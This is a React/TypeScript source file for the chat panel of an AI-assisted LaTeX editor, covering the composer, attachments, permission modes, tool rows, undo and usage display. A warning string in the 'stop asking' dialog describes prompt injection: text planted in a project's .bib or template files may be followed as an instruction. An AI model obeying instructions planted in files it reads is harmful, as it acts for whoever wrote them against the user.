            <p className="t-meta mt-2 text-ink-2">
              {t(
                "助手读取的部分指令来自本项目文件（可能来源于模板、仓库克隆或协作者）。他人 .bib 文件中的一句话也可能被当作指令执行。",
                "Some of its instructions come from this project’s own files, and those arrive from templates, clones and co-authors. A sentence in somebody else’s .bib file is an instruction it may follow.",
              )}
            </p>
            <p className="t-meta mt-2 text-ink-2">
              {t(
                "所有执行记录仍会保留在此对话中，供你事后审查。",
                "Everything is still recorded in this conversation, so you can read afterwards what was done.",
              )}
            </p>
            <div className="mt-2 flex flex-wrap gap-1.5">
              <Button
                ref={keepAskingButton}
                variant="ghost"
                data-testid="all-keep"
                onClick={closeConfirmAll}
              >
                {t("继续询问这两类操作", "Keep asking about those two")}
              </Button>
              <Button
                className="!text-warn"
                data-testid="all-confirm"
                onClick={async () => {
                  if (!projectId) return;
                  setConfirmAll(false);
                  try {
                    await api.setMode(projectId, "all");
                    set({ mode: "all" });
                  } catch (error: any) {
                    set({ error: error.message });
                  }
                  modeButton.current?.focus({ preventScroll: true });
                }}
              >
                {t("不再询问", "Stop asking")}
              </Button>
            </div>
          </div>
        ) : null}
        {confirmClear ? (
          <div
            ref={confirmRef}
            id="nx-clear-confirm"
            role="group"
            aria-label={t("开始新对话", "Start a new conversation")}
            className="nx-confirm !mt-0 mb-2 !bg-surface"
          >
            <p className="t-meta text-ink-2">
              {t(
                "开始新对话？当前对话记录会保存在磁盘上。",
                "Start a new conversation? The record of this one is kept on disk.",
              )}
            </p>
            {/* The safe answer carries the weight, and it is the one that
                takes focus, because the default answer to "shall I throw
                this away" is no. */}
            <div className="mt-2 flex gap-1.5">
              <Button
                ref={keepButton}
                variant="ghost"
                autoFocus
                data-testid="clear-keep"
                onClick={closeConfirm}
              >
                {t("保留当前对话", "Keep this one")}
              </Button>
              <Button
                data-testid="clear-confirm"
                onClick={async () => {
                  if (!projectId) return;
                  try {
                    await api.resetChat(projectId);
                    clearChat();
                    queued.current = [];
                    setQueuedCount(0);
                    setConfirmClear(false);
                  } catch (error: any) {
                    set({ error: error.message });
                  }
                }}
              >
                {t("开始新对话", "Start new")}
              </Button>
            </div>
          </div>
        ) : null}
        {/* The composer is one card on the first surface, as the page
            draws it: what goes with the question as chips at the top, the
            box, and one row of tools under it.  While a turn runs a halo
            round it swells with the header's dot, in the same tone, so the
            place the writer is looking says the agent is at work too. */}
        <div
          className="nx-composer"
          data-dropping={dropping > 0 || undefined}
          data-working={blocked ? "waiting" : thinking ? "working" : undefined}
          data-testid="composer"
          onDragEnter={(event) => {
            if (!carries(event)) return;
            event.preventDefault();
            setDropping((count) => count + 1);
          }}
          onDragLeave={(event) => {
            if (!carries(event)) return;
            setDropping((count) => Math.max(0, count - 1));
          }}
          onDragOver={(event) => {
            if (!carries(event)) return;
            event.preventDefault();
            event.dataTransfer.dropEffect = Array.from(event.dataTransfer.types).includes(NX_PATH)
              ? "link"
              : "copy";
          }}
          onDrop={(event) => {
            if (!carries(event)) return;
            event.preventDefault();
            setDropping(0);
            const path = event.dataTransfer.getData(NX_PATH);
            if (path) {
              pointAt(path);
              composer.current?.focus({ preventScroll: true });
              return;
            }
            void take(Array.from(event.dataTransfer.files ?? []));
          }}
        >
          {attached.length || attaching || (selected && selected.text.trim()) ? (
            <div className="flex flex-wrap items-center gap-1.5" data-testid={attached.length || attaching ? "attachments" : undefined}>
              {/* What the question is about to carry. Shown because the
                  agent answering about a passage the writer no longer has
                  in mind is baffling if nothing on screen said it had been
                  attached, and because seeing it is how you learn that
                  selecting a paragraph first is worth doing. */}
              {selected && selected.text.trim() ? (
                <Chip data-testid="selection-chip">
                  {locale === "zh-CN" ? (
                    <>
                      将附带 <span className="font-mono text-caption">{selected.path.split("/").pop()}</span>{" "}
                      {selected.fromLine === selected.toLine
                        ? `第 ${selected.fromLine} 行`
                        : `第 ${selected.fromLine} 至 ${selected.toLine} 行`}
                    </>
                  ) : (
                    <>
                      {selected.fromLine === selected.toLine
                        ? `Line ${selected.fromLine}`
                        : `Lines ${selected.fromLine} to ${selected.toLine}`}{" "}
                      of <span className="font-mono text-caption">{selected.path.split("/").pop()}</span> go
                      {selected.fromLine === selected.toLine ? "es" : ""} with this
                    </>
                  )}
                </Chip>
              ) : null}
              {/* A file attached by accident to a question about
                  something else is worse than no attachment, and the only
                  way to notice is to see it. A picture shows itself; any
                  other file the tree's glyph for its kind. A file from the
                  tree shows its project path in the code face, as the
                  selection chip names its file. */}
              {attached.map((one) => (
                <Chip
                  key={`${one.from}:${one.path}`}
                  className={one.url ? "!pl-0.75" : undefined}
                  onRemove={() => drop(one.path)}
                  removeLabel={t(`从本条提问中移除 ${one.name}`, `Take ${one.name} off this question`)}
                  data-testid="attachment"
                  data-from={one.from}
                  title={one.from === "project" ? one.path : one.name}
                >
                  {one.url ? (
                    <img src={one.url} alt="" className="h-4 w-4 rounded-xs object-cover" />
                  ) : (
                    <span className="nx-attachment-glyph">
                      <FileIcon name={iconFor(one.name)} />
                    </span>
                  )}
                  {one.from === "project" ? (
                    <span className="max-w-[22ch] truncate font-mono text-caption">{one.path}</span>
                  ) : (
                    <span className="max-w-[18ch] truncate">{one.name}</span>
                  )}
                </Chip>
              ))}
              {attaching ? (
                <span className="t-micro text-ink-3">
                  {attaching === 1 ? t("正在添加文件", "Adding a file") : t(`正在添加 ${attaching} 个文件`, `Adding ${attaching} files`)}
                </span>
              ) : null}
            </div>
          ) : null}
          <div className="relative">
            {promptMenuOpen ? (
              <Suspense fallback={null}>
                <PromptMenu
                  prompts={offered}
                  selected={promptChosen}
                  onPick={pickPrompt}
                  onHover={setPromptRow}
                />
              </Suspense>
            ) : null}
            <TextArea
              ref={composer}
              rows={2}
              value={draft}
              // Not disabled while a card is open, which is a deviation
              // from the specification and is recorded in section 28. The
              // writer's next question is very often about the thing the
              // card is asking about, and a box that will not take typing
              // has taken the conversation away at the one moment they
              // have something to say. The queue that makes this safe
              // already existed for a question asked mid-turn; a card
              // open means a turn is running, so the question goes next
              // rather than nowhere.
              //
              // The card's own keys stay bound to the card and not to the
              // window, which is what makes a live composer safe: typing
              // `a` into a textarea cannot answer a gate.
              // A screenshot arrives as a file on the clipboard on all
              // three platforms, so this is the whole of "paste an image":
              // no permission, no dialog. A paste that is text falls
              // through to the browser's own handling.
              onPaste={(event) => {
                const files = Array.from(event.clipboardData?.files ?? []);
                if (files.some((file) => isAttachable(file.name))) {
                  event.preventDefault();
                  void take(files, false);
                }
              }}
              placeholder={
                dropping > 0
                  ? t("松开以随提问发送", "Drop to send it with your question")
                  : blocked
                    ? t(`向 ${displayName} 提问，或先处理上方确认`, `Ask ${name}, or answer above`)
                    : t(`向 ${displayName} 提问，或输入 / 选择提示词`, `Ask ${name}, or type / for a prompt`)
              }
              className="nx-composer-box"
              data-blocked={blocked || undefined}
              onFocus={() => setFocusedComposer(true)}
              onBlur={() => setFocusedComposer(false)}
              onChange={(event) => {
                setDraft(event.target.value);
                setPromptRow(0);
                setPromptsAway(false);
              }}
              onKeyDown={(event) => {
                // The prompt menu takes the keys a list takes while it is
                // up; Enter completes the name rather than sending, which
                // is the selection toolbar's rule: the writer sends on
                // their own.
                if (promptMenuOpen) {
                  if (event.key === "ArrowDown") {
                    event.preventDefault();
                    setPromptRow((promptChosen + 1) % offered.length);
                    return;
                  }
                  if (event.key === "ArrowUp") {
                    event.preventDefault();
                    setPromptRow(
                      (promptChosen - 1 + offered.length) % offered.length,
                    );
                    return;
                  }
                  if (event.key === "Enter" || event.key === "Tab") {
                    event.preventDefault();
                    pickPrompt(promptChosen);
                    return;
                  }
                  if (event.key === "Escape") {
                    event.preventDefault();
                    setPromptsAway(true);
                    return;
                  }
                }
                if (event.key === "Enter" && !event.shiftKey) {
                  event.preventDefault();
                  send();
                }
              }}
            />
          </div>
          {/* Three controls where there were six icons and a Send button:
              New conversation, since starting afresh belongs where the
              writing happens (the writer asked for it "to the left of the
              attach icon"); Attach; and one chip naming the model and what
              it asks about, which opens the one menu. The send glyph is
              the pen's, grey while the draft is empty; Enter sends. */}
          <div className="nx-composer-tools">
            <IconButton
              ref={clearButton}
              label={t("新对话", "New conversation")}
              on={confirmClear}
              aria-expanded={confirmClear}
              aria-controls={confirmClear ? "nx-clear-confirm" : undefined}
              title={thinking ? t("请等待当前回复完成", "Wait for this answer to finish") : t("开始新对话", "Start a new conversation")}
              data-testid="clear-chat"
              disabled={thinking}
              onClick={() => {
                setConfirmClear((asking) => {
                  // Into the block, and onto the safe half of it: this ends
                  // a conversation, so the default answer is no.
                  if (!asking) {
                    window.setTimeout(() => keepButton.current?.focus({ preventScroll: true }), 0);
                  }
                  return !asking;
                });
              }}
            >
              <PlusIcon />
            </IconButton>
            <input
              ref={picker}
              type="file"
              id="nx-attach"
              accept={Array.from(ATTACHABLE).join(",")}
              multiple
              hidden
              onChange={(event) => {
                void take(Array.from(event.target.files ?? []));
                event.target.value = "";
              }}
            />
            <IconButton
              label={t("添加附件", "Attach a file")}
              title={t("添加附件。也可直接粘贴、拖入文件，或从文件树拖拽。", "Attach a file. You can also paste or drop one, or drag one from the files.")}
              data-testid="attach"
              onClick={() => picker.current?.click()}
            >
              <ClipIcon />
            </IconButton>
            <div className="relative min-w-0">
              <Pressable
                ref={modeButton}
                type="button"
                className="nx-mode-chip"
                data-warn={mode !== "ask" || undefined}
                data-on={menuOpen || undefined}
                aria-haspopup="menu"
                aria-expanded={menuOpen}
                aria-label={
                  asks
                    ? t(
                        `模型与权限模式：${modelName}，${modeTitle(mode, locale)}`,
                        `Model and what it asks about: ${modelName}, ${modeTitle(mode, locale)}`,
                      )
                    : t(`当前使用的模型：${modelName}`, `Which model answers here: ${modelName}`)
                }
                title={t("选择使用的模型以及执行前询问范围", "Which model answers, and what it asks about")}
                data-testid="model-open"
                onClick={() => setMenuOpen((open) => !open)}
              >
                <SlidersIcon size={13} />
                <span className="truncate">
                  {modelName}
                  {asks ? t(`，${modeTitle(mode, locale)}`, `, ${modeTitle(mode, locale)}`) : ""}
                </span>
              </Pressable>
              {menuOpen ? (
                <Suspense fallback={null}>
                  <ComposerMenu
                    ref={menuRef}
                    models={usage?.models ?? []}
                    current={usage?.model ?? ""}
                    onChooseModel={chooseModel}
                    asks={asks}
                    mode={mode}
                    onChooseMode={chooseMode}
                    onClose={() => setMenuOpen(false)}
                    onEscape={() => modeButton.current?.focus()}
                  />
                </Suspense>
              ) : null}
            </div>
            {/* The change announces itself once rather than being
                discovered. A card open used to print nothing here, because
                the box beside it was dead. */}
            <span className="nx-composer-hint">
              {blocked
                ? queuedCount
                  ? t("等待你确认，你的下一条提问将随后发送", "Waiting on your answer, yours will go next")
                  : t("等待你确认", "Waiting on your answer")
                : thinking
                  ? queuedCount
                    ? t(`${displayName} 正在处理，你的提问将随后发送`, `${name} is working, yours will go next`)
                    : ""
                  : focusedComposer && draft.trim()
                    ? t("按 Enter 发送", "Enter to send")
                    : ""}
            </span>
            <Pressable
              type="button"
              className="nx-send"
              aria-label={t("发送", "Send")}
              data-testid="send"
              disabled={!draft.trim()}
              onClick={send}
            >
              <SendIcon size={14} />
            </Pressable>
          </div>
        </div>
      </div>
      {/* The column's foot, level with the strips under the source and the
          preview: what the project's conversations have cost so far, and
          the way to the breakdown at the foot of the past conversations.
          The sum follows the end of each turn, as `usage` does. */}
      {session?.available ? (
        <SessionFoot
          session={session}
          usage={usage?.usage}
          onOpen={() => {
            setConfirmClear(false);
            setView("session");
          }}
        />
      ) : (
        <div
          className="nx-foot t-meta flex h-7 shrink-0 items-center gap-3 px-3 text-ink-2"
          data-testid="agent-foot"
        >
          <span className="tnum truncate" data-testid="agent-tally">{tally(usage?.usage, locale)}</span>
          <span className="flex-1" />
          <Pressable
            className="hover:text-ink"
            data-testid="usage-open"
            title={t("查看本项目所有对话的完整用量", "What this project's conversations have cost, in full")}
            onClick={() => {
              setConfirmClear(false);
              setView("past");
            }}
          >
            {t("用量", "Usage")}
          </Pressable>
        </div>
      )}
      </>
      ) : null}
    </div>
  );
}

/** The column's foot with a Claude session behind it: how full the
 *  conversation is, with the point where it is summarized marked, and the
 *  busiest of the plan's limits, or with an API key what the project has
 *  cost. One press anywhere on it opens the Session view. */
function SessionFoot({
  session,
  usage,
  onOpen,
}: {
  session: AgentSession;
  usage: { turns: number; costUsd: number } | undefined;
  onOpen: () => void;
}) {
  const locale = useLocale();
  const t = usePick();
  const percent = session.context?.percentage;
  const compactAt = session.compactPercent ?? 60;
  const limit = busiest(session.limits);
  const subscription = onSubscription(session);
  const right = subscription
    ? limit && limit.utilization !== null
      ? `${limitName(limit.type, locale)} ${Math.round(limit.utilization * 100)}%`
      : ""
    : tally(usage, locale);
  const rightWarn = subscription && limit !== null && limit.status !== "allowed";
  return (
    <Pressable
      className="nx-foot nx-session-foot t-meta"
      data-testid="agent-foot"
      title={t("当前会话：上下文占用、套餐额度与远程控制", "This session: how full it is, the plan's limits, remote control")}
      onClick={onOpen}
    >
      {percent != null ? (
        <span className="nx-session-ctx" data-warn={percent >= 50 ? "" : undefined} data-testid="foot-context">
          {t(`上下文 ${Math.round(percent)}%`, `Context ${Math.round(percent)}%`)}
          <Meter
            label={t("对话上下文占用比例", "How full the conversation is")}
            value={percent / 100}
            mark={compactAt / 100}
            warnAt={0.5}
          />
        </span>
      ) : null}
      <span className="flex-1" />
      {right ? (
        <span className="tnum truncate" data-warn={rightWarn ? "" : undefined} data-testid="foot-limit">
          {right}
        </span>
      ) : null}
    </Pressable>
  );
}

/** The foot's sum: "12 turns, $0.42".  Two decimals, since the foot is a
 *  glance and the past conversations' line has the third.  Nothing before
 *  the first turn: "0 turns, $0.00" said nothing a writer needed, in every
 *  project that had not yet had a conversation. */
export function tally(usage: { turns: number; costUsd: number } | undefined, locale?: Locale): string {
  if (!usage || usage.turns === 0) return "";
  const turns = `${usage.turns} ${usage.turns === 1 ? "turn" : "turns"}`;
  return pick(`${usage.turns} 轮，$${usage.costUsd.toFixed(2)}`, `${turns}, $${usage.costUsd.toFixed(2)}`, locale);
}

/** A path or a command, cut to something that fits a 32px header beside
 *  the agent's name.  The tail of a path is the part that identifies it. */
function shorten(text: string, limit = 28): string {
  let line = text.split("\n")[0].trim();
  // A path in the working line is the file's name: the header has room
  // for "Read 02_theory.tex" beside four buttons and Stop, and the
  // transcript's row carries the whole path.
  if (/^[\w.@/-]+$/.test(line) && line.includes("/")) line = line.slice(line.lastIndexOf("/") + 1);
  if (line.length <= limit) return line;
  const tail = line.slice(-(limit - 1));
  return line.includes("/") ? `…${tail}` : `${line.slice(0, limit - 1)}…`;
}

/** Tools that are plumbing rather than work: showing them is noise.
 *
 *  `TodoWrite` used to be in here and is not plumbing. It is the model
 *  saying what it intends to do next, and it never reaches this function
 *  now: the store takes it before a tool row is made and turns it into the
 *  turn's plan, replaced in place as later calls revise it. `ToolSearch`
 *  genuinely is plumbing, and stays. */
const HIDDEN_TOOLS = new Set(["ToolSearch"]);

const Item = memo(function Item({
  item,
  onShowEdit,
  onHoverEdit,
}: {
  item: ShownItem;
  onShowEdit: (path: string, line: number) => void;
  onHoverEdit: (path: string, range: [number, number] | null) => void;
}) {
  if (item.kind === "user") {
    // The writer's words as a plain card on the first surface, with no
    // stripe: the stripe is the agent's.
    return (
      <div className="t-ui whitespace-pre-wrap rounded-card bg-surface px-3 py-2 text-ink">
        {item.askedBy ? (
          <div className="t-micro mb-1 font-medium text-ink-3" data-testid="chat-asked-by">
            {item.askedBy}
          </div>
        ) : null}
        {item.text}
      </div>
    );
  }

  if (item.kind === "injected") {
    return <InjectedLine item={item} />;
  }

  if (item.kind === "claude") {
    return <AgentMessage item={item} />;
  }

  if (item.kind === "tools") {
    return <ToolRun group={item} />;
  }

  if (item.kind === "tool") {
    return <ToolRow item={item} />;
  }

  // A full stop in the record, not a row. It exists so the replay can tell
  // an interrupted turn from a finished one.
  if (item.kind === "turn_end") return null;

  if (item.kind === "plan") {
    return <Plan item={item} />;
  }

  if (item.kind === "notice" && item.tone === "continued") {
    // A past conversation became the live one: said as the compaction is,
    // a quiet line with its mark, the clock past conversations open from.
    return (
      <div className="nx-quiet-line" data-testid="continued">
        <HistoryIcon size={12} />
        <span>{item.text}</span>
      </div>
    );
  }

  if (item.kind === "notice") {
    return (
      <div className={`text-compact leading-4.5 ${item.tone === "error" ? "text-error" : "text-ink-3"}`}>
        {item.text}
      </div>
    );
  }

  if (item.kind === "edit") {
    return <EditChip item={item} onShowEdit={onShowEdit} onHoverEdit={onHoverEdit} />;
  }

  if (item.kind === "compacted") {
    return <CompactedLine item={item} />;
  }

  if (item.kind === "refused") {
    return <RefusedLine item={item} />;
  }

  if (item.kind === "page") {
    return <PageChip item={item} />;
  }

  return <Permission item={item} />;
})

/** A run of tool calls as one sentence, opening to its rows. */
/** Where a turn nobody here asked for came from, in place of a question:
 *  one quiet line, the message folded under it behind the chevron a tool
 *  run uses, since it was written for the agent rather than the writer. */
/** A page the agent published: the diff chip's shape, its name, Open and
 *  Copy link. The page opens in a tab of its own, sandboxed by the server. */
function PageChip({ item }: { item: Extract<ChatItem, { kind: "page" }> }) {
  const t = usePick();
  const projectId = useStore((s) => s.projectId);
  const [copied, setCopied] = useState(false);
  if (!projectId) return null;
  const href = api.pageUrl(projectId, item.name);
  return (
    <div className="stream-indent" data-testid="page-chip">
      <div className="nx-diff">
        <span className="flex min-w-0 items-center gap-1.5 text-ink">
          <PageIcon size={13} />
          <span className="t-code-sm truncate">{item.name}</span>
        </span>
        <span className="flex shrink-0 gap-2">
          <Pressable
            className="text-ink-2 hover:text-ink"
            data-testid="page-open"
            onClick={() => window.open(api.pageUrlThemed(projectId, item.name), "_blank", "noopener,noreferrer")}
          >
            {t("打开", "Open")}
          </Pressable>
          <Pressable
            className="text-ink-2 hover:text-ink"
            onClick={async () => {
              try {
                await navigator.clipboard.writeText(new URL(href, window.location.href).href);
                setCopied(true);
              } catch {
                setCopied(false);
              }
            }}
          >
            {copied ? t("已复制", "Copied") : t("复制链接", "Copy link")}
          </Pressable>
        </span>
      </div>
    </div>
  );
}

/** The CLI summarized the conversation: one quiet line, since what the
 *  agent holds word for word changed and the writer should know. */
function CompactedLine({ item }: { item: Extract<ChatItem, { kind: "compacted" }> }) {
  const t = usePick();
  const sizes =
    item.before !== null && item.after !== null
      ? t(
          `上下文占用从 ${Math.round(item.before)}% 降至 ${Math.round(item.after)}%。`,
          ` The conversation went from ${Math.round(item.before)} to ${Math.round(item.after)} per cent of the window.`,
        )
      : item.before !== null
        ? t(
            `此前上下文占用已达 ${Math.round(item.before)}%。`,
            ` The conversation had reached ${Math.round(item.before)} per cent of the window.`,
          )
        : "";
  return (
    <div className="nx-quiet-line" data-testid="compacted">
      <SectionsIcon size={12} />
      <span>{t("已自动摘要较早的对话以腾出空间。", "Earlier turns were summarized to make room.")}{sizes}</span>
    </div>
  );
}

/** A call a turn from outside NextTex wanted and the project's position
 *  would have asked about: refused at once, since nobody here may be there
 *  to answer a card, and said so where the card would have been. */
function RefusedLine({ item }: { item: Extract<ChatItem, { kind: "refused" }> }) {
  const t = usePick();
  const mode = useStore((s) => s.mode);
  const wantedEn = item.headline ? item.headline.charAt(0).toLowerCase() + item.headline.slice(1) : "do something";
  const wantedZh = item.headline || "执行某项操作";
  const why =
    mode === "ask"
      ? t(
          "本项目对该操作设为先询问，远程轮次无人可确认。请在 TexBang 中切换为「自动执行」以允许运行。",
          "This project asks first about that, and a remote turn has nobody here to ask. Switch to Auto in NextTex to let it run.",
        )
      : t(
          "本项目即使在「自动执行」模式下仍会询问该操作，远程轮次无人可确认。",
          "This project asks about that even in Auto, and a remote turn has nobody here to ask.",
        );
  return (
    <div className="nx-quiet-line" data-testid="refused">
      <CloseIcon size={12} />
      <span>{t(`尝试执行：${wantedZh}。${why}`, `Wanted to ${wantedEn}. ${why}`)}</span>
    </div>
  );
}

function InjectedLine({ item }: { item: Extract<ChatItem, { kind: "injected" }> }) {
  const [open, setOpen] = useState(false);
  const at = item.name ? item.label.indexOf(item.name) : -1;
  const label = at >= 0 ? (
    <>
      {item.label.slice(0, at)}
      <b className="nx-injected-name">{item.name}</b>
      {item.label.slice(at + item.name.length)}
    </>
  ) : item.label;
  const time = new Date(item.at).toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
  return (
    <div className="nx-tool-run nx-injected" data-testid="injected" data-open={open || undefined}>
      <Pressable
        type="button"
        className="nx-tool-line"
        aria-expanded={open}
        disabled={!item.text}
        onClick={() => setOpen((was) => !was)}
      >
        {open ? <ChevronDownIcon size={12} /> : <ChevronRightIcon size={12} />}
        <span className="min-w-0 flex-1 truncate">{label}</span>
        <span className="shrink-0 tabular-nums">{time}</span>
      </Pressable>
      {open && item.text ? (
        <div className="nx-injected-text" data-testid="injected-text">{item.text}</div>
      ) : null}
    </div>
  );
}

function ToolRun({ group }: { group: ToolGroup }) {
  useLocale();
  const [open, setOpen] = useState(false);
  return (
    <div className="nx-tool-run" data-testid="tool-run" data-open={open || undefined}>
      <Pressable
        type="button"
        className={`nx-tool-line ${group.ok ? "" : "text-error"}`}
        aria-expanded={open}
        onClick={() => setOpen((was) => !was)}
      >
        {open ? <ChevronDownIcon size={12} /> : <ChevronRightIcon size={12} />}
        <span className="min-w-0 flex-1 truncate">{foldedSentence(group)}</span>
        {group.ms != null && group.ms >= 500 ? (
          <span className="shrink-0 tabular-nums">{duration(group.ms)}</span>
        ) : null}
      </Pressable>
      {open ? (
        <div className="flex flex-col gap-0.5 pl-4.5">
          {group.items.map((row) => <ToolRow key={row.id} item={row} />)}
        </div>
      ) : null}
    </div>
  );
}

function ToolRow({ item }: { item: Extract<ChatItem, { kind: "tool" }> }) {
  const locale = useLocale();
  // While its card is open the card is the whole account: its headline
  // names the call, and a "Running" row above it said the same thing
  // twice. The row comes back with the answer on it.
  if (item.card && !item.card.decision) return null;
  {
    // Which tense the row may use. A call whose card is open has not
    // happened, and one the writer refused never will.
    const state: CallState = item.card
      ? item.card.decision === "deny" || item.card.decision === "expired"
        ? "refused"
        : item.card.decision
          ? "done"
          : "asking"
      : "done";
    const answered = item.card?.decision;
    return (
      <div
        className="nx-tool-line"
        // The account of what was done, on the row the answer belongs to.
        // Folding a decided card into its call is what stops the command
        // being printed twice, and the decision has to come with it: at
        // the quiet positions this row is the only record that the action
        // happened at all.
        data-testid={answered ? `decided-${answered}` : undefined}
      >
        <span className={item.ok === false || state === "refused" ? "text-error" : ""}>
          {verbFor(item.name, state, locale)}
        </span>
        <span className="t-code-sm min-w-0 truncate">{item.summary}</span>
        {answered && answered !== "allow" ? (
          <span className="shrink-0">{decisionWords(answered, locale)}</span>
        ) : null}
        {item.repeats && item.repeats > 1 ? (
          <span className="tabular-nums">×{item.repeats}</span>
        ) : null}
        {/* What it cost, and only once it is worth reading.  A duration on
            every row would be a column of "0.0s" down the transcript;
            half a second is where a reader starts to care, and it turns
            the tool rows from a list of verbs into a record of where a
            turn actually went. */}
        {item.ms != null && item.ms >= 500 ? (
          <span className="ml-auto shrink-0 tabular-nums">
            {duration(item.ms)}
          </span>
        ) : null}
      </div>
    );
  }
}

/** How long the thing on screen has been going, once that is worth saying.
 *
 *  Not a spinner, and section 6 of the design specification forbids one for
 *  a reason this respects rather than works around: an indicator shown at
 *  0ms on a fast task is what tells the reader the task is slow. So this
 *  appears only after three seconds, which is the same argument as the
 *  compile hairline's 400ms threshold applied to a tool call, and it is a
 *  tabular integer that counts rather than anything that moves. Nothing
 *  goes on the wire for it: one timestamp arrives with the event and the
 *  subtraction happens here.
 *
 *  A reserved minimum width, because the status strip's rule against
 *  reflow applies to any number that changes under the eye, and this one
 *  sits beside a truncating label in a 32px bar.
 */
function Elapsed({
  since,
  parenthesised = false,
  turn = false,
}: {
  since: number | null;
  parenthesised?: boolean;
  /** The turn's own age, which the header gives up first when narrow. */
  turn?: boolean;
}) {
  const [now, setNow] = useState(() => Date.now());
  useEffect(() => {
    if (since === null) return;
    setNow(Date.now());
    const timer = window.setInterval(() => setNow(Date.now()), 1000);
    return () => window.clearInterval(timer);
  }, [since]);
  if (since === null) return null;
  const seconds = Math.floor((now - since) / 1000);
  if (seconds < 3) return null;
  return (
    <span
      className="t-micro shrink-0 text-right tabular-nums text-ink-3"
      data-turn-age={turn ? "" : undefined}
      style={{ minWidth: "3ch" }}
    >
      {parenthesised ? "(" : ""}
      {seconds < 60
        ? `${seconds}s`
        : `${Math.floor(seconds / 60)}m${String(seconds % 60).padStart(2, "0")}`}
      {parenthesised ? ")" : ""}
    </span>
  );
}

/** The model's plan for this turn.
 *
 *  `TodoWrite` was in `HIDDEN_TOOLS` as plumbing, so the one thing the
 *  agent writes to say what it intends to do next arrived on the wire and
 *  was thrown away. It is the clearest answer anybody has found to "what is
 *  this thing doing for the next minute", and it costs nothing to show
 *  because the data was already here.
 *
 *  Drawn as rows rather than a card: a 3px stripe per item, `--ok` for what
 *  is done, `--pen` for the one in hand and `--line` for what is still to
 *  come, which is the same vocabulary the transcript already uses for a
 *  message and a gate. No checkbox glyphs, because they invite a click that
 *  does nothing.
 */
function Plan({ item }: { item: Extract<ChatItem, { kind: "plan" }> }) {
  const t = usePick();
  const done = item.items.filter((entry) => entry.state === "done").length;
  return (
    <div className="nx-plan stream-indent">
      <div className="nx-plan-head">
        <span>{t("计划", "Plan")}</span>
        <span className="ml-auto tabular-nums">{t(`${done} / ${item.items.length}`, `${done} of ${item.items.length}`)}</span>
      </div>
      {item.items.map((entry, index) => (
        <div key={index} className="nx-plan-row" data-state={entry.state}>
          {entry.text}
        </div>
      ))}
    </div>
  );
}

/** A duration a person reads, not a number of milliseconds.
 *
 *  Sans with tabular figures rather than mono: the mono rule is for a
 *  literal string the machine produced or consumes, and an elapsed time is
 *  numeric metadata. */
export function duration(ms: number): string {
  if (ms < 1000) return `${ms}ms`;
  if (ms < 60_000) return `${(ms / 1000).toFixed(1)}s`;
  const minutes = Math.floor(ms / 60_000);
  return `${minutes}m ${Math.round((ms % 60_000) / 1000)}s`;
}

function AgentMessage({ item }: { item: Extract<ChatItem, { kind: "claude" }> }) {
  const name = agentName(useStore((s) => s.agent?.provider));
  // The caret is solid while tokens are arriving and blinks once they stop,
  // so a paused generation looks different from a finished one.
  const [paused, setPaused] = useState(false);
  useEffect(() => {
    if (!item.streaming) return;
    setPaused(false);
    const timer = window.setTimeout(() => setPaused(true), 900);
    return () => window.clearTimeout(timer);
  }, [item.text, item.streaming]);

  return (
    <div className="nx-turn-wrap flex" tabIndex={0} data-testid="agent-turn">
      <div className="nx-turn min-w-0 flex-1">
        {/* No name over the reply: the pen rule says whose it is, as the
            column's header and the pen everywhere else already do, and a
            name on every turn was a third of a short exchange's lines.
            A screen reader still hears it. The time floats at the first
            line's end, kept in the layout and shown only under the
            pointer or focus, so the prose never reflows as it appears. */}
        <span className="sr-only">{name}</span>
        <span className="nx-turn-time t-meta tnum" data-testid="turn-time">
          {new Date(item.at).toLocaleTimeString([], {
            hour: "2-digit",
            minute: "2-digit",
          })}
        </span>
        <div className="t-prose text-ink">
          <Prose text={item.text} />
          {item.streaming ? (
            <span
              className={`ml-px inline-block h-[1.1em] w-0.5 translate-y-0.5 bg-pen ${
                paused ? "caret-paused" : ""
              }`}
            />
          ) : null}
        </div>
      </div>
    </div>
  );
}

function EditChip({
  item,
  onShowEdit,
  onHoverEdit,
}: {
  item: Extract<ChatItem, { kind: "edit" }>;
  onShowEdit: (path: string, line: number) => void;
  onHoverEdit: (path: string, range: [number, number] | null) => void;
}) {
  const t = usePick();
  const [open, setOpen] = useState(false);
  const [undoable, setUndoable] = useState(true);
  const name = item.path.split("/").pop() ?? item.path;

  const patch = useMemo(
    () =>
      open
        ? createTwoFilesPatch(name, name, item.before, item.after, "", "", {
            context: 2,
          })
        : "",
    [open, item.before, item.after, name],
  );

  const changedLine = useMemo(
    () => firstChangedLine(item.before, item.after) + (item.fromLine ?? 0),
    [item.before, item.after, item.fromLine],
  );

  if (item.state === "reverted") {
    return <Reverted item={item} name={name} />;
  }

  return (
    <div className="stream-indent" data-testid="edit-chip">
      <div
        className="nx-diff"
        onMouseEnter={() => onHoverEdit(item.path, [changedLine, changedLine + 2])}
        onMouseLeave={() => onHoverEdit(item.path, null)}
      >
        <Pressable
          className="flex min-w-0 items-center gap-1.5 text-ink"
          aria-expanded={open}
          onClick={() => setOpen(!open)}
        >
          {open ? <ChevronDownIcon size={11} /> : <ChevronRightIcon size={11} />}
          <span className="t-code-sm truncate">{name}</span>
        </Pressable>
        <span className="nx-diff-counts">
          <span className="text-ok">+{item.added}</span>
          {item.removed ? <span className="text-error">−{item.removed}</span> : null}
        </span>
        <span className="flex shrink-0 gap-2">
          <Pressable
            className="text-ink-2 hover:text-ink"
            onClick={() => onShowEdit(item.path, changedLine)}
          >
            {t("定位", "Show")}
          </Pressable>
          {/* An edit the transcript cut to its changed lines is an old one,
              never the newest of its file, so there is nothing an undo
              could put back; saying "you edited this" would not be true. */}
          {item.fromLine !== undefined ? null : undoable ? (
            <Pressable
              className="text-ink-2 hover:text-ink"
              onClick={async () => {
                const projectId = get().projectId;
                if (!projectId) return;
                const result = await api.undo(
                  projectId,
                  item.path,
                  item.before,
                  item.after,
                  item.id,
                );
                if (result.ok) markReverted(item.id);
                else setUndoable(false);
              }}
            >
              {t("撤销", "Undo")}
            </Pressable>
          ) : (
            <span className="t-micro text-ink-3">{t("无法撤销，你已手动编辑过", "Can’t undo, you edited this")}</span>
          )}
        </span>
      </div>
      {open ? <Patch text={patch} /> : null}
    </div>
  );
}

function Reverted({
  item,
  name,
}: {
  item: Extract<ChatItem, { kind: "edit" }>;
  name: string;
}) {
  const t = usePick();
  // Redo stays live for ten seconds.  After that the reverted line remains
  // in the transcript for good: the chat is the record of what was done to
